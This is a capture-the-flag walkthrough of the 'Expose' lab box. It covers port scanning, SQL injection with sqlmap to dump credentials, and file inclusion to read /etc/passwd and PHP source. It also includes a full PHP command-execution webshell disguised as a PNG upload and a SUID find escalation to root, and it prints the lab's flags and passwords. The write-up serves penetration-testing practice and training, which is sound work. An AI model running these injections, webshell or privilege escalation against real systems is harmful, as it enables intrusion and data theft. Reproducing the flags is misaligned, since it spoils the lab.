Got the Target IP

Lets run an nmap scan 
```
nmap -sV -sC 10.49.141.135
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 11:24 +0530
Stats: 0:00:27 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 13.37% done; ETC: 11:28 (0:02:55 remaining)
Stats: 0:01:24 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 31.41% done; ETC: 11:28 (0:01:58 remaining)
Stats: 0:01:34 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 36.75% done; ETC: 11:28 (0:01:58 remaining)
Stats: 0:02:36 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 80.31% done; ETC: 11:27 (0:00:26 remaining)
Nmap scan report for 10.49.141.135
Host is up (0.0069s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.0.8 or later
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.154.169
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 47:0c:f0:67:10:d6:f2:9a:3a:e3:2c:0a:24:bb:6f:1e (RSA)
|   256 17:cd:f0:5b:5c:34:bd:28:46:91:83:5c:47:e8:72:f2 (ECDSA)
|_  256 b4:d9:42:db:01:cb:c1:7d:fe:d2:1e:c7:b9:71:f2:5c (ED25519)
53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.16.1-Ubuntu
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 195.63 seconds

```

Intresting! there is an ftp server open, lets try accessing it 

```
ftp 10.49.141.135
Connected to 10.49.141.135.
220 Welcome to the Expose Web Challenge.
Name (10.49.141.135:gh0st): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls 
229 Entering Extended Passive Mode (|||17701|)
150 Here comes the directory listing.
226 Directory send OK.
ftp> pwd
Remote directory: /
ftp> ls -la
229 Entering Extended Passive Mode (|||39156|)
150 Here comes the directory listing.
drwxr-xr-x    2 0        121          4096 Jun 11  2023 .
drwxr-xr-x    2 0        121          4096 Jun 11  2023 ..
226 Directory send OK.
ftp> cd ..
250 Directory successfully changed.
ftp> pwd
Remote directory: /
ftp> ls -la
229 Entering Extended Passive Mode (|||46976|)
150 Here comes the directory listing.
drwxr-xr-x    2 0        121          4096 Jun 11  2023 .
drwxr-xr-x    2 0        121          4096 Jun 11  2023 ..
226 Directory send OK.
ftp> exit
221 Goodbye.

```

Creds used  

```
Name: anonymous
Password: anonymous
```

well the ftp returned nothing all of the dirs were empty it was a dead end 

Lets extend our nmap scan because at first we just scanned till 1000 ports 

```
nmap -p- --min-rate 2000 10.49.141.135
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 11:33 +0530
Nmap scan report for 10.49.141.135
Host is up (0.011s latency).
Not shown: 65530 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
53/tcp   open  domain
1337/tcp open  waste
1883/tcp open  mqtt

Nmap done: 1 IP address (1 host up) scanned in 11.94 seconds

```

Lets do a gobuster scan 

```
gobuster dir -u http://10.49.141.135:1337 -w /usr/share/seclists/Discovery/Web-Content/big.txt   
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.49.141.135:1337
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htpasswd            (Status: 403) [Size: 280]
.htaccess            (Status: 403) [Size: 280]
admin                (Status: 301) [Size: 321] [--> http://10.49.141.135:1337/admin/]
admin_101            (Status: 301) [Size: 325] [--> http://10.49.141.135:1337/admin_101/]
javascript           (Status: 301) [Size: 326] [--> http://10.49.141.135:1337/javascript/]
phpmyadmin           (Status: 301) [Size: 326] [--> http://10.49.141.135:1337/phpmyadmin/]
server-status        (Status: 403) [Size: 280]
Progress: 20481 / 20481 (100.00%)
===============================================================
Finished
===============================================================

```


Two admin portals.....lets work towards them

```
curl http://10.49.141.135:1337/admin_101/

```

Found a login form with pre-filled email: `hacker@root.thm`. That's... subtle.

Lets test the login endpoint

```
curl -X POST http://10.49.141.135:1337/admin_101/includes/user_login.php \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=hacker@root.thm&password=admin" \
  -v
Note: Unnecessary use of -X or --request, POST is already inferred.
*   Trying 10.49.141.135:1337...
* Established connection to 10.49.141.135 (10.49.141.135 port 1337) from 192.168.154.169 port 33332 
> POST /admin_101/includes/user_login.php HTTP/1.1
> Host: 10.49.141.135:1337
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> Content-Type: application/x-www-form-urlencoded
> Content-Length: 36
> 
* upload completely sent off: 36 bytes
< HTTP/1.1 200 OK
< Date: Wed, 16 Dec 2026 06:38:31 GMT
< Server: Apache/2.4.41 (Ubuntu)
< Content-Length: 111
< Content-Type: application/json
< 
{
    "status": "error",
    "messages": [
        "SELECT * FROM user WHERE email = 'hacker@root.thm'"
    ]
* Connection #0 to host 10.49.141.135:1337 left intact
}          
```

Holy that literally shows a SQL query

Lets work towards it

```
sqlmap -u "http://10.49.141.135:1337/admin_101/includes/user_login.php" --data="email=hacker@root.thm&password=test" --method=POST --dbs
```

Enumerated six databases 
- information_schema
- mysql
- performance_schema
- phpmyadmin
- sys
- expose

Lets dive in expose database it looks kinda promising

```
sqlmap -u "http://10.49.141.135:1337/admin_101/includes/user_login.php" --data="email=hacker@root.thm&password=test" --method=POST -D expose --tables
```

Contains two tables 

user and config

Now lets see what actually exists in the tables 

```
sqlmap -u "http://10.49.141.135:1337/admin_101/includes/user_login.php" \
--data="email=hacker@root.thm&password=test" \
-D expose -T user --columns --batch
```

The user table contains 4 columns 

```
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| created  | timestamp    |
| email    | varchar(512) |
| id       | int          |
| password | varchar(512) |
+----------+--------------+

```

Now lets actually get the contents

```
sqlmap -u "http://10.49.141.135:1337/admin_101/includes/user_login.php" \
--data="email=hacker@root.thm&password=test" \
-D expose -T user --dump --batch
```

Found the password 

```
+----+-----------------+---------------------+--------------------------------------+
| id | email           | created             | password                             |
+----+-----------------+---------------------+--------------------------------------+
| 1  | hacker@root.thm | 2023-02-21 09:05:46 | VeryDifficultPassword!!#@#@!#!@#1231 |
+----+-----------------+---------------------+--------------------------------------+

```

Lets also search the config table 

```
sqlmap -u "http://10.49.141.135:1337/admin_101/includes/user_login.php" \
--data="email=hacker@root.thm&password=test" \
-D expose -T config --columns --batch
```

this is what config has 

```
+----+------------------------------+-----------------------------------------------------+
| id | url                          | password                                            |
+----+------------------------------+-----------------------------------------------------+
| 1  | /file1010111/index.php       | 69c66901194a6486176e81f5945b8929 (easytohack)       |
| 3  | /upload-cv00101011/index.php | // ONLY ACCESSIBLE THROUGH USERNAME STARTING WITH Z |
+----+------------------------------+-----------------------------------------------------+

```

Well lets dive in

```
curl http://10.49.141.135:1337/file1010111/index.php  
```

Perfect. This confirms that `/file1010111/index.php` is a **password-protected page**, and we've already recovered its password from the database.

lets use curl 

```
curl -i -X POST \
-d "password=easytohack" \
http://10.49.141.135:1337/file1010111/index.php
```

Hidden hint in the source: `<span style="display: none;">Hint: Try file or view as GET parameters?</span>`

```
curl -X POST "http://10.49.141.135:1337/file1010111/index.php?file=/etc/passwd" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "password=easytohack"
```

Bingo revealed the entire /etc/passwd

One  interesting note : 

```
zeamkish:x:1001:1001:Zeam Kish,1,1,:/home/zeamkish:/bin/bash
```

Lets understand this 

```
|Field|Value|Meaning|
|---|---|---|
|Username|`zeamkish`|Account name|
|Password field|`x`|Password hashes are stored elsewhere|
|UID|`1001`|User ID|
|GID|`1001`|Primary group ID|
|Home|`/home/zeamkish`|Home directory|
|Shell|`/bin/bash`|Login shell|
```

Lets try uploading 
```
curl -X POST http://10.49.141.135:1337/upload-cv00101011/index.php \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "password=zeamkish"

```

Yay it accepts png 

```
cat > webshell.png << 'EOF'
<?php
if(isset($_GET['cmd'])) {
    echo '<pre>';
    system($_GET['cmd']);
    echo '</pre>';
}
if(isset($_GET['file'])) {
    echo '<pre>';
    echo file_get_contents($_GET['file']);
    echo '</pre>';
}
if(!isset($_GET['cmd']) && !isset($_GET['file'])) {
    echo '<h2>Webshell Active</h2>';
    echo '<p>Usage: ?cmd=ls or ?file=/etc/passwd</p>';
}
?>
EOF
```

```
curl -X POST "http://10.49.141.135:1337/file1010111/index.php?file=php://filter/convert.base64-encode/resource=../upload-cv00101011/index.php" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "password=easytohack"
```

Decode the base64 output to reveal 

```
$targetDir = "upload_thm_1001/";
```

```
curl -X POST "http://10.49.141.135:1337/file1010111/index.php?file=../upload-cv00101011/upload_thm_1001/webshell.png&cmd=id" \
  -d "password=easytohack"
```

We have code execution

Lets connect to ssh
```
ssh zeamkish@10.49.141.135
```

Password : easytohack@123

```
zeamkish@ip-10-49-141-135:~$ ls -la
total 36
drwxr-xr-x 3 zeamkish zeamkish 4096 Jul  6  2023 .
drwxr-xr-x 4 root     root     4096 Jun 30  2023 ..
-rw-rw-r-- 1 zeamkish zeamkish    5 Jul  6  2023 .bash_history
-rw-r--r-- 1 zeamkish zeamkish  220 Jun  8  2023 .bash_logout
-rw-r--r-- 1 zeamkish zeamkish 3771 Jun  8  2023 .bashrc
drwx------ 2 zeamkish zeamkish 4096 Jun  8  2023 .cache
-rw-r--r-- 1 zeamkish zeamkish  807 Jun  8  2023 .profile
-rw-r----- 1 zeamkish zeamkish   27 Jun  8  2023 flag.txt
-rw-rw-r-- 1 root     zeamkish   34 Jun 11  2023 ssh_creds.txt
```

```
zeamkish@ip-10-49-141-135:~$ cat flag.txt
```

FOUND THE FIRST FLAG 

```
THM{USER_FLAG_1231_EXPOSE}
```

Lets hunt for the root flag now 

```
find / -type f -perm -u=s -ls 2>/dev/null
```

JACKPOT

```
-rwsr-x--- 1 root zeamkish 320160 Feb 18 2020 /usr/bin/find
```

```
/usr/bin/find . -exec /bin/bash -p \; -quit
```

Got the root access

```
bash-5.0# whoami
root
```

```
bash-5.0# cat /root/flag.txt
```

GOT THE ROOT FLAG

```
THM{ROOT_EXPOSED_1001}
```

